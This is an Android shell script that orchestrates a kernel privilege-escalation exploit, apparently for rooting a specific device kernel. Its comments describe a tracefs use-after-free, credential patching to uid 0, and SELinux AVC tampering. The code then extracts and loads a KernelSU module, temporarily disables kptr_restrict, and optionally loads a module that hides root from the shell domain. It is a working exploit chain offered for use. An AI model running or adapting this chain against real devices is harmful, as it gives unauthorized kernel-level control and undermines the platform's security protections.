#!/system/bin/sh
# CVE-2026-97935 + CVE-2026-99163 — app entry (g160, multi-manager).
#
# Runs as shell uid 2000 from the App's Shizuku shell on a clean boot:
#   extract ksud + kernelsu.ko from the selected manager APK (userspace only)
#   run cve97935 --bundle (CVE97935_ENFORCING=1): pre-S1 task/cred lookup +
#     locate a controlled fake-H dgram buffer -> S1 tracefs hist UAF, worker
#     immediately reclaims freed D with a blocked ctl_buf fake D (no kread
#     while named_triggers dangles) -> T2 writes (in-place cred patch: uid 0 +
#     full caps; SID stays shell, enforcing stays 1, never writes
#     selinux_state) -> patch AVC nodes (capability sys_module + system
#     module_load, re-paired if the AVC shrinker reclaims one) -> in-process
#     init_module kernelsu.ko -> KSU escape_to_root_for_init (u:r:ksu:s0) ->
#     stage/label ksud, ksud install/features/launch Nova in the ksu domain as
#     uid 0 -> remove T2/read trigger/synth kst -> clean exit.  KO kopatch
#     gets KO_PATCH_TRACK=0 (keeps ksu_cred domain) and KO_PATCH_SKIP_HB=1.
#
# Contract with the App: prints DONE on success, FAIL=... on error, and
# HB_MANAGER=... for the manager verdict.  The engine log is copied to
# /sdcard/cccodroid/CVE97935-97935.log so it survives the App's tmp cleanup.
set -u
D=$(cd "$(dirname "$0")" && pwd)
H=/data/local/tmp
BIN="$D/cve97935"
LIVE="${CVE97935_LIVE_LOG:-$D/CVE97935-live.log}"
mkdir -p /data/local/tmp/cveapp 2>/dev/null; chmod 777 /data/local/tmp/cveapp 2>/dev/null
# Keep the previous run's live log (e.g. a panic mid-run) before truncating.
if [ -s "$LIVE" ]; then
    _prev="$D/CVE97935-prev-$(date +%Y%m%d-%H%M%S).log"
    cp -f "$LIVE" "$_prev" 2>/dev/null || true
fi
# Also surface the engine's durable per-boot trace (fdatasync'd on every line)
# on /sdcard, so a panic's last line survives even if the sdcard log did not.
_t=$(ls -1t /data/local/tmp/cveapp/cve97935-trace-*.log 2>/dev/null | head -1)
if [ -n "$_t" ]; then
    _td="$D/CVE97935-trace-$(basename "$_t" .log | sed 's/^cve97935-trace-//').log"
    [ -f "$_td" ] || cp -f "$_t" "$_td" 2>/dev/null || true
fi
: > "$LIVE" 2>/dev/null || { echo "FAIL=live_log"; exit 1; }

log() { printf '[97935] %s\n' "$*" | tee -a "$LIVE"; }
fail() {
    printf 'FAIL=%s\n' "$*" | tee -a "$LIVE"
    echo "HB_MANAGER=fail"
    tail -n 30 "$LIVE" 2>/dev/null
    exit 1
}

launch_manager() {
    _pkg="$1"
    [ -n "$_pkg" ] || return 0
    COMP=$(cmd package resolve-activity --brief -a android.intent.action.MAIN \
        -c android.intent.category.LAUNCHER -p "$_pkg" 2>/dev/null | tail -1)
    case "$COMP" in
        "$_pkg"/*)
            log "launch manager $_pkg"
            timeout 2 cmd activity start-activity -n "$COMP" >/dev/null 2>&1
            ;;
        *) log "manager component unresolved ($_pkg)" ;;
    esac
}

# Optional SuSFS guard LKM (app switch -> CVE99491_SUSFS=1).  Best effort:
# runs after KSU is live and su works, so a failure is reported but never
# gates the root result.  suspatch rewrites the module's imports/vermagic
# for the running kernel, then ksud insmods the patched copy in ksu context.
load_susfs() {
    KO="$D/susfs_guard_lkm.ko"
    PAT="$D/susfs_guard_lkm.patched.ko"
    LOADER="$D/susfs_load.sh"
    if [ ! -f "$KO" ]; then
        log "[susfs] FAIL=asset_missing"
        echo "HB97935_SUSFS=fail reason=asset_missing"
        return 1
    fi
    [ -x "$D/suspatch" ] || chmod 755 "$D/suspatch" 2>/dev/null
    if [ ! -x "$D/suspatch" ]; then
        log "[susfs] FAIL=patcher_missing"
        echo "HB97935_SUSFS=fail reason=patcher_missing"
        return 1
    fi
    KSUD2=""
    for K in /data/adb/ksud /data/adb/ksu/bin/ksud "$D/cve97935-bundle/ksud"; do
        if [ -x "$K" ]; then KSUD2="$K"; break; fi
    done
    if [ -z "$KSUD2" ]; then
        log "[susfs] FAIL=ksud_missing"
        echo "HB97935_SUSFS=fail reason=ksud_missing"
        return 1
    fi
    VM="$(uname -r) SMP preempt mod_unload modversions aarch64"
    cat > "$LOADER" <<EOF
#!/system/bin/sh
if [ -d /sys/module/susfs_guard_lkm ]; then
    echo "[susfs] already loaded"
    exit 0
fi
KP=\$(cat /proc/sys/kernel/kptr_restrict 2>/dev/null)
[ -n "\$KP" ] || KP=2
echo 0 > /proc/sys/kernel/kptr_restrict 2>/dev/null
"$D/suspatch" "$KO" "$PAT" "$VM"
rc=\$?
echo "\$KP" > /proc/sys/kernel/kptr_restrict 2>/dev/null
echo "[susfs] patch_rc=\$rc"
[ \$rc -eq 0 ] || exit 1
"$KSUD2" insmod "$PAT" expose_proc=1 or_su_ctx=u:r:ksu:s0
rc=\$?
echo "[susfs] insmod_rc=\$rc"
if [ -d /sys/module/susfs_guard_lkm ]; then
    echo "[susfs] loaded"
    exit 0
fi
echo "[susfs] FAIL=not_loaded"
exit 1
EOF
    chmod 755 "$LOADER"
    # /sys/module is hidden from the shell domain by SuSFS, so the verdict
    # comes from the root loader's exit status (it checks as uid 0/ksu).
    S_OUT=$("$SU" -c "sh $LOADER" 2>&1)
    S_RC=$?
    printf '%s\n' "$S_OUT" | tee -a "$LIVE"
    if [ "$S_RC" -eq 0 ]; then
        case "$S_OUT" in
            *"already loaded"*)
                log "[susfs] already loaded"
                echo "HB97935_SUSFS=already_loaded" ;;
            *)
                log "[susfs] ok"
                echo "HB97935_SUSFS=ok" ;;
        esac
        return 0
    fi
    log "[susfs] FAIL=not_loaded rc=$S_RC"
    echo "HB97935_SUSFS=fail reason=not_loaded"
    return 1
}

resolve_manager() {
    _req="${CVE99491_MANAGER:-}"
    _flv="${CVE99491_FLAVOR:-}"
    if [ -n "$_req" ]; then
        pm path "$_req" 2>/dev/null | grep -q '^package:' && { echo "$_req"; return 0; }
        return 1
    fi
    case "$_flv" in
        sukisu|nova) _want="com.sukisu.nova" ;;
        official) _want="me.weishu.kernelsu" ;;
        next) _want="com.rifsxd.ksunext" ;;
        fina) _want="me.yuki.fina" ;;
        bakasu) _want="" ;;
        *) _want="com.sukisu.nova me.weishu.kernelsu com.rifsxd.ksunext me.yuki.fina" ;;
    esac
    if [ "$_flv" = "bakasu" ]; then
        pm list packages 2>/dev/null | sed -n 's/^package://p' | grep -iE 'bakasu|resuki' | head -1
        return 0
    fi
    for _p in $_want; do
        if [ -n "$(pm path "$_p" 2>/dev/null)" ]; then
            echo "$_p"
            return 0
        fi
    done
    return 1
}

find_ksud_lib() {
    _d="$1"
    for _n in "$_d/lib/arm64/libksud.so" "$_d/lib/arm64-v8a/libksud.so"; do
        [ -r "$_n" ] && { echo "$_n"; return 0; }
    done
    for _n in "$_d"/lib/arm64/*.so "$_d"/lib/arm64-v8a/*.so; do
        [ -r "$_n" ] || continue
        if grep -a -q 'extract-binary' "$_n" 2>/dev/null; then
            echo "$_n"
            return 0
        fi
    done
    return 1
}

case "$(uname -r)" in
    *g160d27909d27*) : ;;
    *) fail "kernel_not_supported $(uname -r)" ;;
esac
[ -x "$BIN" ] || fail engine_missing

if grep -q '^kernelsu ' /proc/modules 2>/dev/null \
   || { [ -x /system/bin/su ] && timeout 5 /system/bin/su -c id 2>/dev/null | grep -q 'uid=0'; }; then
    log "当前 boot 已有 KSU/root，跳过 97935 链（避免同一 boot 重复写内核）"
    PKG=$(resolve_manager 2>/dev/null || true)
    [ -n "$PKG" ] && launch_manager "$PKG"
    echo "HB_MANAGER=already_root"
    echo DONE
    exit 0
fi
BID=$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)
if [ -f "$H/.cve97935_armed" ] && [ "$(cat "$H/.cve97935_armed" 2>/dev/null)" = "$BID" ]; then
    log "本 boot 已执行过 97935 链（boot_id=$BID），禁止重复；请整机重启后再试"
    fail "already_ran_this_boot"
fi

PKG=$(resolve_manager 2>/dev/null || true)
[ -n "$PKG" ] || fail manager_not_found
case "$PKG" in
    com.sukisu.nova) FLAVOR="nova" ;;
    me.weishu.kernelsu) FLAVOR="official" ;;
    com.rifsxd.ksunext) FLAVOR="next" ;;
    me.yuki.fina) FLAVOR="fina" ;;
    *bakasu*|*resuki*|*baka*) FLAVOR="bakasu" ;;
    *) fail "manager_not_supported $PKG" ;;
esac
A=$(pm path "$PKG" 2>/dev/null | sed -n 's/^package://p' | head -1)
[ -n "$A" ] || fail manager_not_installed
LIB=$(find_ksud_lib "$(dirname "$A")") || fail manager_lib_not_found

# Cache the ksud copy + extracted kernelsu.ko under $D/cve97935-cache so a
# new boot can skip the ~7.3 MB copy, the extract-binary run and sha256.
C="$D/cve97935-cache"
SIG=$(stat -c '%n:%s:%Y' "$LIB" 2>/dev/null)
CACHE_HIT=0
if [ -f "$C/stamp" ] && [ -s "$C/ksud" ] && [ -s "$C/manager.ko" ]; then
    C_SIG=""; C_NAME=""; C_SIZE=""; C_SHA=""
    { IFS= read -r C_SIG; IFS= read -r C_NAME; \
      IFS= read -r C_SIZE; IFS= read -r C_SHA; } < "$C/stamp" 2>/dev/null
    if [ "$C_SIG" = "$SIG" ] && [ -n "$C_SHA" ]; then
        KNAME="$C_NAME"; KO_SIZE="$C_SIZE"; KO_SHA="$C_SHA"
        CACHE_HIT=1
    fi
fi
if [ "$CACHE_HIT" = 1 ]; then
    log "cache hit: $KNAME ($KO_SIZE B, ko_sha=$KO_SHA)"
else
    rm -rf "$C"; mkdir -p "$C" || fail mkdir_cache
    cp -f "$LIB" "$C/ksud" || fail copy_ksud
    chmod 755 "$C/ksud"
    KO="$C/manager.ko"
    NAMES="android15-6.6_kernelsu.ko"
    G=$(grep -a -o -E '[A-Za-z0-9._-]*kernelsu[A-Za-z0-9._-]*\.ko' "$C/ksud" 2>/dev/null | sort -u)
    for n in $G; do
        case " $NAMES " in *" $n "*) : ;; *) NAMES="$NAMES $n" ;; esac
    done
    NAMES="$NAMES kernelsu.ko"
    ok=0
    for N in $NAMES; do
        "$C/ksud" debug extract-binary "$N" "$KO" >/dev/null 2>&1
        if [ -s "$KO" ]; then
            KNAME="$N"
            ok=1
            break
        fi
    done
    [ "$ok" = 1 ] || fail manager_module_extract
    chmod 644 "$KO"
    KO_SIZE=$(stat -c %s "$KO" 2>/dev/null)
    KO_SHA=$(sha256sum "$KO" 2>/dev/null | cut -d' ' -f1)
    {
        printf '%s\n' "$SIG"
        printf '%s\n' "$KNAME"
        printf '%s\n' "$KO_SIZE"
        printf '%s\n' "$KO_SHA"
    } > "$C/stamp"
    log "extracted $KNAME ($KO_SIZE B)"
fi
log "manager=$PKG flavor=$FLAVOR lib=$(basename "$LIB") ko_sha=$KO_SHA"

B="$D/cve97935-bundle"
rm -rf "$B"; mkdir -p "$B" || fail mkdir_bundle
put() { ln -s "$1" "$2" 2>/dev/null || cp -f "$1" "$2"; }
printf 'RELEASE=%s\nFLAVOR=%s\nID=%s-g160\nPACKAGE=%s\n' "$(uname -r)" "$FLAVOR" "$FLAVOR" "$PKG" > "$B/meta" || fail write_meta
put "$D/cve97935-syms.txt" "$B/syms.txt" || fail copy_syms
put "$D/cve97935-kopatch" "$B/kopatch" || fail copy_kopatch
put "$D/hb-patchko" "$B/hb-patchko" || fail copy_patchko
put "$D/cve53361-ko_patch" "$B/cve53361-ko_patch" || fail copy_ko_patch
put "$C/ksud" "$B/ksud" || fail copy_ksud
put "$C/manager.ko" "$B/manager.ko" || fail copy_ko
chmod 755 "$B/kopatch" "$B/hb-patchko" "$B/cve53361-ko_patch" "$B/ksud"

OUT="$D/cve97935-out"
rm -rf "$OUT"; mkdir -p "$OUT" || fail mkdir_out
chmod 777 "$OUT"
mkdir -p "$H/cve97935" 2>/dev/null; chmod 777 "$H/cve97935" 2>/dev/null
echo "$BID" > "$H/.cve97935_armed"
log "97935 start (bundle=$B)"
env CVE97935_CPU_A=6 CVE97935_CPU_B=2 CVE97935_ENFORCING=1 "$BIN" --bundle "$B" --out "$OUT" 2>&1 | tee -a "$LIVE"
for f in "$OUT"/ksu-install.log "$OUT"/ksu-features.log "$OUT"/ksu-launch.log; do
    if [ -s "$f" ]; then
        printf -- '--- %s ---\n' "$(basename "$f")" | tee -a "$LIVE"
        tee -a "$LIVE" < "$f"
    fi
done
if ! grep -q 'FINAL STATE enforce=1 tracing_on=0 hist_left=0 synth_left=0' "$LIVE"; then
    fail "engine_not_clean"
fi
if ! grep -q '^kernelsu ' /proc/modules 2>/dev/null; then
    fail "ksu_not_live"
fi
SU=""
try_su() {
    [ -x "$1" ] || return 1
    timeout 5 "$1" -c 'id' 2>/dev/null | grep -q 'uid=0'
}
i=0
while [ "$i" -lt 15 ] && [ -z "$SU" ]; do
    i=$((i+1))
    for s in /system/bin/su /data/adb/ksu/bin/su; do
        if try_su "$s"; then SU="$s"; break; fi
    done
    [ -n "$SU" ] || sleep 0.2
done
[ -n "$SU" ] || fail su_unavailable
log "su=$SU enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
if [ "${CVE99491_SUSFS:-0}" = "1" ]; then
    log "susfs=1 (KSU 就绪后加载 susfs_guard_lkm)"
    load_susfs || true
fi
echo "[管理器] launch $PKG"
echo "HB_MANAGER=ok"
echo DONE
exit 0
